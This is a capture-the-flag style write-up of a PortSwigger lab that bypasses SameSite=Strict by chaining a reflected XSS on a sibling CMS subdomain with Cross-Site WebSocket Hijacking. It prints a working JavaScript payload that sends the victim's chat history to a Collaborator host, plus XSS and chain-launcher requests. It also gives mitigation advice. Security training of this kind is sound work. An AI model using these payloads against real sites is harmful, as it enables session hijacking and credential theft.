# 001_en_samesite_strict_bypass_via_sibling_domain.md

# 📘 PortSwigger Lab: SameSite Strict bypass via sibling domain

<a id="top"></a>

🔗 **Official Lab:** https://portswigger.net/web-security/learning-paths/csrf/csrf-bypassing-samesite-restrictions-via-vulnerable-sibling-domains/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain  
🎯 **Topic:** CSRF — Cross-Site WebSocket Hijacking (CSWSH) + SameSite=Strict bypass via XSS on a sibling domain  
🧪 **Difficulty:** Practitioner  
✅ **Status:** Solved  
🛠 **Tools:** Burp Suite (Proxy, WebSockets history, Collaborator, Repeater), Exploit Server, Burp's built-in Chromium browser  
🔑 **Credentials:** `wiener:peter` (own account; victim's credentials exfiltrated during the attack)

---

## 📑 Contents
- [001\_en\_samesite\_strict\_bypass\_via\_sibling\_domain.md](#001_en_samesite_strict_bypass_via_sibling_domainmd)
- [📘 PortSwigger Lab: SameSite Strict bypass via sibling domain](#-portswigger-lab-samesite-strict-bypass-via-sibling-domain)
  - [📑 Contents](#-contents)
  - [🎯 Goal](#-goal)
  - [🧠 Short Theory](#-short-theory)
  - [🧩 Core Idea](#-core-idea)
  - [🗺 Attack Scheme](#-attack-scheme)
  - [🔍 Step 1 — Study the Live Chat Feature](#-step-1--study-the-live-chat-feature)
  - [🔍 Step 2 — Confirm the CSWSH Vulnerability](#-step-2--confirm-the-cswsh-vulnerability)
  - [🔍 Step 3 — Diagnose the SameSite=Strict Block](#-step-3--diagnose-the-samesitestrict-block)
  - [🔍 Step 4 — Identify a Vulnerability on the Sibling Domain](#-step-4--identify-a-vulnerability-on-the-sibling-domain)
  - [🔍 Step 5 — Verify Same-Site Context of the Sibling Domain](#-step-5--verify-same-site-context-of-the-sibling-domain)
  - [🔍 Step 6 — Bypass SameSite via the XSS Gadget](#-step-6--bypass-samesite-via-the-xss-gadget)
  - [🔍 Step 7 — Deliver the Exploit Chain to the Victim](#-step-7--deliver-the-exploit-chain-to-the-victim)
  - [📨 Example Requests](#-example-requests)
  - [📥 Example Result](#-example-result)
  - [🧾 Complete Attack Chain](#-complete-attack-chain)
  - [🔬 Why the Attack Worked](#-why-the-attack-worked)
  - [🧠 SameSite-Strict context](#-samesite-strict-context)
  - [❌ Common Mistakes](#-common-mistakes)
  - [🛡 Mitigation](#-mitigation)
  - [✅ Checklist](#-checklist)
  - [🧾 Conclusion](#-conclusion)

---

<a id="goal"></a>
## 🎯 Goal
The live chat feature is vulnerable to **Cross-Site WebSocket Hijacking (CSWSH)**. The session cookie is set with `SameSite=Strict`, blocking cookies on cross-site requests. The task:

1. Use the exploit server to perform a CSWSH attack that exfiltrates the victim's chat history to the default Burp Collaborator server.
2. The chat history contains the victim's login credentials in plain text.
3. Log in to the victim's account to solve the lab.

<a id="theory"></a>
## 🧠 Short Theory
**Cross-Site WebSocket Hijacking (CSWSH)** exploits the fact that the WebSocket handshake is a plain HTTP GET request — the browser automatically attaches cookies, and the WebSocket protocol has no built-in origin checking enforcement. If the server doesn't validate the `Origin` header, an attacker's page can open a WebSocket to the target and read/receive data with the victim's session.

**SameSite=Strict** blocks the session cookie on cross-site requests, which normally kills CSWSH: the handshake goes out cookie-less and the attacker only gets an anonymous session.

**Sibling domains** share the same registrable domain (e.g. `cms-LAB-ID.web-security-academy.net` vs `LAB-ID.web-security-academy.net`). For SameSite purposes, a cookie set for the registrable domain is valid on **all sibling subdomains** — a request from one subdomain to another is a **same-site request**. If a sibling domain hosts a script-injection flaw (reflected XSS) whose output can initiate requests to the main site, the browser treats those requests as same-site and attaches all cookies — **SameSite=Strict is fully bypassed**.

<a id="idea"></a>
## 🧩 Core Idea
Chain of four weaknesses:

1. **CSWSH:** `GET /chat` WebSocket handshake has no unpredictable tokens; sending `READY` makes the server dump the entire chat history.
2. **SameSite=Strict** blocks the session cookie on the cross-site handshake — the naive CSWSH payload gets only an anonymous session.
3. **Sibling domain `cms-LAB-ID...`** leaks via `Access-Control-Allow-Origin` header, hosts a reflected XSS in the `username` login parameter, and works via GET (method override-able).
4. **Same-site context:** since the sibling domain belongs to the same site, the XSS-triggered WebSocket handshake to the main domain carries the victim's session cookie — Strict does not apply.

The exfiltration: XSS on the sibling domain runs the CSWSH payload → chat history (with credentials) → POST to Burp Collaborator.

<a id="attack-scheme"></a>
## 🗺 Attack Scheme
1. **Recon:** Send chat messages; inspect the WebSocket handshake `GET /chat` — no unpredictable tokens.
2. **Behavior:** Refreshing the chat page sends `READY` → server responds with the entire chat history.
3. **PoC:** CSWSH script on the exploit server exfiltrates `onmessage` data to Collaborator → works, but only an anonymous (empty) history: cookie not sent.
4. **Diagnosis:** Handshake response shows `SameSite=Strict` → cross-site handshake is cookie-less.
5. **Sibling domain:** `Access-Control-Allow-Origin` reveals `cms-LAB-ID...`; its login form reflects `username` → reflected XSS; works via GET.
6. **Chain:** URL-encode the CSWSH payload → inject via `document.location` to `cms-.../login?username=...` → the XSS runs the WebSocket exfiltration same-site.
7. **Deliver:** Exploit to victim → Collaborator receives the victim's chat history with credentials → log in as the victim → solved.

<a id="step1"></a>
## 🔍 Step 1 — Study the Live Chat Feature
In Burp's browser, opened the live chat feature and sent a few messages. In Proxy > HTTP history found the WebSocket handshake — the most recent `GET /chat` request:

```http
GET /chat HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_WIENER
Connection: Upgrade
Upgrade: websocket
```

**No CSRF token or other unpredictable parameters** — potential CSWSH if SameSite restrictions can be bypassed.

Refreshed the live chat page. In Proxy > **WebSockets history** observed that on refresh the browser sends a `READY` message, and the server responds with the **entire chat history** — the data we want to exfiltrate.

<a id="step2"></a>
## 🔍 Step 2 — Confirm the CSWSH Vulnerability
In Burp, opened the **Collaborator** tab and clicked **Copy to clipboard** to obtain a fresh payload.

On the exploit server, created a CSWSH proof of concept:

```html
<script>
    var ws = new WebSocket('wss://LAB-ID.web-security-academy.net/chat');
    ws.onopen = function() {
        ws.send("READY");
    };
    ws.onmessage = function(event) {
        fetch('https://COLLABORATOR-PAYLOAD.oastify.com', {method: 'POST', mode: 'no-cors', body: event.data});
    };
</script>
```

- Opens the WebSocket to the target's `/chat` endpoint from the exploit server's origin.
- Sends `READY` on connect → triggers the full chat history dump.
- Every incoming message is POSTed to Collaborator (`mode: 'no-cors'` avoids CORS preflight issues).

Stored and viewed the exploit. In Collaborator clicked **Poll now** → received an HTTP interaction → the WebSocket connection opened and data flowed out.

<a id="step3"></a>
## 🔍 Step 3 — Diagnose the SameSite=Strict Block
The PoC worked but exfiltrated only the **brand new (anonymous) session's** history — not useful. Checked the handshake request triggered by the script (most recent `GET /chat` in HTTP history):

- **Session cookie was NOT sent** with the request.
- In the handshake response, the session cookie is set with **explicit `SameSite=Strict`**:

```http
Set-Cookie: session=...; SameSite=Strict
```

*Conclusion: cross-site handshakes are cookie-less. The CSWSH must be launched from a same-site context.*

<a id="step4"></a>
## 🔍 Step 4 — Identify a Vulnerability on the Sibling Domain
Studied the proxy history: responses for resources like scripts and images contain an **`Access-Control-Allow-Origin`** header revealing a sibling domain:

```
https://cms-LAB-ID.web-security-academy.net
```

Visited this URL in the browser → discovered an additional **login form**.

Submitted arbitrary credentials → the username is reflected in the response inside the "Invalid username" message.

Injected an XSS payload via the `username` parameter:

```
<script>alert(1)</script>
```

**Result:** `alert(1)` fired — viable reflected XSS vector.

Sent the `POST /login` request with the XSS payload to Repeater → right-click → **Change request method** → GET still produced the same reflected response.

Right-click → **Copy URL**, visited the resulting GET URL in the browser → XSS still triggered.

```
https://cms-LAB-ID.web-security-academy.net/login?username=<script>alert(1)</script>&password=anything
```

<a id="step5"></a>
## 🔍 Step 5 — Verify Same-Site Context of the Sibling Domain
The sibling domain `cms-LAB-ID.web-security-academy.net` shares the registrable domain with the main site. Therefore, a request initiated from the sibling domain to the main domain is a **same-site request** — the browser attaches all site cookies regardless of `SameSite=Strict`.

*Conclusion: the reflected XSS on the sibling domain can launch the CSWSH attack without SameSite mitigation.*

<a id="step6"></a>
## 🔍 Step 6 — Bypass SameSite via the XSS Gadget
Recreated the CSWSH script and **URL-encoded the entire payload**, then embedded it as the `username` parameter of the sibling domain's login endpoint:

```html
<script>
    document.location = "https://cms-LAB-ID.web-security-academy.net/login?username=URL-ENCODED-CSWSH-SCRIPT&password=anything";
</script>
```

Stored and viewed the exploit on yourself. In Collaborator clicked **Poll now** → received **multiple new interactions containing the entire chat history**.

Checked the WebSocket handshake triggered by the script (most recent `GET /chat` in HTTP history): the request **did contain the session cookie** — initiated from the sibling domain, the browser treated it as a same-site request.

<a id="step7"></a>
## 🔍 Step 7 — Deliver the Exploit Chain to the Victim
Delivered the exploit to the victim. In Collaborator clicked **Poll now** → received several new interactions. Studied the HTTP interactions:

- They contained the **victim's chat history**.
- A message within contained the victim's **username and password in plain text**.

Used the obtained credentials to log in to the victim's account → lab solved.

<a id="requests"></a>
## 📨 Example Requests
**WebSocket handshake (legitimate)**
```http
GET /chat HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_WIENER
Connection: Upgrade
Upgrade: websocket
```

**XSS on the sibling domain (GET via method change)**
```http
GET /login?username=<script>alert(1)</script>&password=anything HTTP/1.1
Host: cms-LAB-ID.web-security-academy.net
```

**Chain launcher from the exploit server**
```http
GET /login?username=%3Cscript%3Evar%20ws%20%3D%20new%20WebSocket%28%27wss%3A%2F%2FLAB-ID.web-security-academy.net%2Fchat%27%29%3B...&password=anything HTTP/1.1
Host: cms-LAB-ID.web-security-academy.net
```

**Cookie-carrying CSWSH handshake (from the sibling XSS)**
```http
GET /chat HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_VICTIM
Connection: Upgrade
Upgrade: websocket
```

<a id="response"></a>
## 📥 Example Result
**Recon**
- WebSocket handshake `GET /chat` has no unpredictable tokens → CSWSH candidate.
- Refreshing chat → `READY` → full history dump from the server.

**Naive CSWSH PoC**
- Collaborator receives data, but the handshake carries no session cookie → only anonymous history.

**Diagnosis**
- `Set-Cookie: session=...; SameSite=Strict` → cross-site handshakes are cookie-less.

**Sibling Domain Discovery**
- `Access-Control-Allow-Origin: https://cms-LAB-ID.web-security-academy.net` → sibling domain revealed.
- `username` reflected in "Invalid username" → reflected XSS confirmed via `alert(1)`.
- Works via GET → URL-drivable.

**Chained Exploit**
- Handshake from the sibling XSS carries the session cookie → full chat history exfiltrated.
- Collaborator interactions contain the victim's credentials in plain text → login as victim → solved.

<a id="attack-chain"></a>
## 🧾 Complete Attack Chain
1. Recon: `GET /chat` handshake — no tokens; `READY` → full history dump.
2. CSWSH PoC on the exploit server → exfiltrates only anonymous history (cookie blocked by Strict).
3. Diagnosis: `SameSite=Strict` on the session cookie.
4. Discover sibling `cms-LAB-ID...` via `Access-Control-Allow-Origin`.
5. Reflected XSS in `username` on the sibling domain; works via GET.
6. Exploit: `document.location` → `cms-.../login?username=<URL-encoded CSWSH payload>&password=anything`.
7. XSS runs CSWSH same-site → handshake carries the session cookie → history exfiltrated to Collaborator.
8. Deliver to victim → Collaborator receives the victim's credentials → log in as victim → **Solved**.

<a id="breakdown"></a>
## 🔬 Why the Attack Worked
- **CSWSH:** the WebSocket handshake is a plain GET with cookies auto-attached; no Origin validation, no tokens.
- **READY dump:** a simple client message triggers the server to send the entire chat history — high-value data in one step.
- **SameSite=Strict blocks the naive attack:** cross-site handshakes are cookie-less — proving the defense works, and pointing to what's needed: a same-site launchpad.
- **Sibling domain = same site:** SameSite is scoped to the registrable domain; any subdomain of it is "inside the fence".
- **Reflected XSS on the sibling:** script injection there executes with the power to initiate requests that the browser treats as same-site → cookies attach → CSWSH succeeds.

<a id="pentester"></a>
## 🧠 SameSite-Strict context
1. **SameSite=Strict ≠ immunity:** hunt for same-site launchpads — sibling domains, XSS on the same registrable domain, on-site gadgets.
2. **Read response headers:** `Access-Control-Allow-Origin` often leaks sibling/internal domains worth probing.
3. **Sibling domains are part of your attack surface:** enumerate subdomains of the target and test each for injection flaws.
4. **Chain primitives:** XSS alone or CSWSH alone may be neutralized; together they bypass Strong cookie policies.
5. **Collaborator is the exfiltration channel:** no-cors POST is enough — you don't need to read the response.

<a id="mistakes"></a>
## ❌ Common Mistakes
- **Only testing the naive CSWSH:** without the sibling-domain XSS, the handshake is cookie-less and you exfiltrate only an anonymous history — the lab won't be solved.
- **Forgetting the READY message:** without `ws.send("READY")` the server never dumps the history — nothing to exfiltrate.
- **Not URL-encoding the payload:** the CSWSH script must be **fully** URL-encoded before being placed in the `username` parameter — raw characters break the URL/parameter structure.
- **Testing the XSS via POST only:** the chain launcher uses `document.location` — a GET — so confirm the XSS works via GET (method change in Repeater) before chaining.
- **Polling Collaborator too rarely:** data arrives over time; click **Poll now** after each stage to see the interactions.
- **Looking for the victim's session cookie in the wrong handshake:** confirm the handshake **triggered by the chained payload** (the most recent `GET /chat`) carries the cookie — earlier ones from your own browsing won't.

<a id="defense"></a>
## 🛡 Mitigation
- **Validate the Origin header on the WebSocket handshake** — reject handshakes from unexpected origins; this kills CSWSH regardless of cookies.
- **Add CSRF protection to the handshake** — tokens in the handshake request/URL or a challenge in the WebSocket protocol.
- **Treat sibling domains as part of the attack surface:** fix the reflected XSS on `cms-...` and harden it to the same standard as the main site.
- **Scope session cookies to the exact subdomain** (`Domain` attribute without over-broad scope) where feasible, though SameSite itself is registrable-domain-scoped.
- **SameSite=Strict** — keep it, but never as the sole defense.
- **Don't send credentials in chat messages** — at minimum avoid plaintext secrets in chat history; the exfiltrated data was sensitive.

<a id="checklist"></a>
## ✅ Checklist
- [ ] Studied the live chat WebSocket handshake — no unpredictable tokens
- [ ] Confirmed: refresh → READY → full history dump
- [ ] Built CSWSH PoC exfiltrating to Collaborator
- [ ] Diagnosed: handshake carries no session cookie; `SameSite=Strict` confirmed
- [ ] Discovered sibling domain via Access-Control-Allow-Origin
- [ ] Confirmed reflected XSS in `username` on the sibling domain (works via GET)
- [ ] Built chain: document.location → cms-.../login?username=<URL-encoded CSWSH payload>
- [ ] Confirmed the chained handshake carries the session cookie
- [ ] Collaborator received the full chat history
- [ ] Deliver to victim → credentials obtained → logged in as victim
- [ ] Status: **Solved**

<a id="conclusion"></a>
## 🧾 Conclusion
The lab demonstrates that SameSite=Strict protects only the exact site context — and sibling subdomains are **inside** that context. A reflected XSS on a sibling CMS domain re-launched the CSWSH handshake from a same-site origin, so the browser attached the victim's session cookie and the attacker exfiltrated the chat history containing plaintext credentials. The key lessons: (1) defense mechanisms must be evaluated across the entire registrable domain, not just the main application; (2) CSWSH is defeated not by SameSite alone but by Origin validation on the WebSocket handshake; (3) minor flaws on "unimportant" sibling domains can defeat the main site's strongest cookie policies.

⬆ [Back to top](#top)